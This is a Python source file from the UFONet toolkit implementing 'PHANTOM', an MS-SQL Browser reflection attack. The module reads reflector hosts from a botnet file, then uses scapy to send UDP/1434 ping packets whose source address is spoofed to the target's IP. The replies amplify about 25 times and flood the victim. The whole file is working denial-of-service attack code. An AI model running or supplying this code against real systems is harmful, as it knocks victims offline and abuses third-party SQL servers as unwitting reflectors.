#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
This file is part of the UFONet project, https://ufonet.03c8.net

Copyright (c) 2013/2026 | psy <epsylon@riseup.net>

You should have received a copy of the GNU General Public License along
with UFONet; if not, write to the Free Software Foundation, Inc., 51
Franklin St, Fifth Floor, Boston, MA  02110-1301  USA
"""
from core.mods._attack_common import AttackConfig, AttackError, resolve_target_ip
from core._target import target_host_port
import sys, random, socket
from urllib.parse import urlparse
try:
    from scapy.all import *
except ImportError:
    from core._ensure import ensure
    if ensure('scapy.all', 'scapy') is None:
        print("\nError importing: scapy lib.\n")
        sys.exit(2)
    from scapy.all import *

mssql_file = "botnet/mssql.txt"

# UFONet MS-SQL Resolution Amplification (PHANTOM) - amp factor ~25x (UDP/1434 ping packet)
def phantomize(ip, rounds, cfg=None):
    cfg = cfg if cfg is not None else AttackConfig()
    n=0
    try:
        from core._botnet import load_botnet_file, warn_placeholders
        reflectors, _empty, _all_placeholder = load_botnet_file(mssql_file)
        if _empty:
            print("[Error] [AI] [PHANTOM] botnet/mssql.txt is empty -> [Aborting!]")
            return
        if _all_placeholder:
            warn_placeholders("PHANTOM", mssql_file, kind="mssql")
            return
        payload = b'\x02'
        for x in range(int(rounds)):
            cfg.pace()
            n += 1
            print("[Info] [AI] [PHANTOM] Cloaking 'apparition' ["+str(n)+"] through SQL Browser! -> [SLOWING!]")
            for r in reflectors:
                try:
                    sport = random.randint(2000, 65535)
                    packet = IP(dst=r, src=ip) / UDP(sport=sport, dport=1434) / Raw(load=payload)
                    send(packet, verbose=0)
                    print("[Info] [AI] [PHANTOM] Cloaked 'apparition' ["+str(n)+"] IS INTERACTING WITH ["+r+"] -> [AMPLIFYING!]")
                except Exception:
                    print("[Info] [AI] [PHANTOM] Cloaked 'apparition' ["+str(n)+"] FAILED to reach ["+r+"] -> [PASSING!]")
    except Exception:
        print("[Error] [AI] [PHANTOM] Failing to engage... -> Is still target online? -> [Checking!]")

class MSSQL(object):
    def attacking(self, target, rounds, config=None):
        cfg = config if config is not None else AttackConfig()
        print("[Info] [AI] MS-SQL Amplification (PHANTOM) is ready to fire: [", rounds, "apparitions ]")
        target = target_host_port(target)[0]
        try:
            ip = resolve_target_ip(target, allow_private=cfg.allow_private)
        except AttackError as _gate:
            print("[Error] [AI] [PHANTOM] " + str(_gate))
            return
        phantomize(ip, rounds, cfg)
